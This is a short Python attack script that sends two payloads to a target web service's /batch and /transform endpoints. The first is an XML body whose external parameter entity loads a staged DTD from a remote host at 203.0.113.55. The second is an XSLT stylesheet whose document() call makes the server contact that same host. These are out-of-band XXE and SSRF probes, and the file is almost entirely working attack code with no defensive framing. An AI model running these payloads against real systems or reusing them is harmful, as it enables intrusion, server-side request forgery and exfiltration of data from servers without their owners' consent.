#!/usr/bin/env python3
import requests
import sys

BATCH_XML = """<?xml version="1.0"?>
<!DOCTYPE messages [
  <!ENTITY % dtd SYSTEM "http://203.0.113.55:8080/stage.dtd">
  %dtd;
]>
<messages><item>ping</item></messages>
"""

XSLT_DOC = """<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('http://203.0.113.55:8080/hit?x=1')"/>
  </xsl:template>
</xsl:stylesheet>
"""


def main():
    url = sys.argv[1]
    requests.post(url + "/batch", data=BATCH_XML, headers={"Content-Type": "application/xml"})
    requests.post(url + "/transform", data=XSLT_DOC, headers={"Content-Type": "application/xml"})


if __name__ == "__main__":
    main()
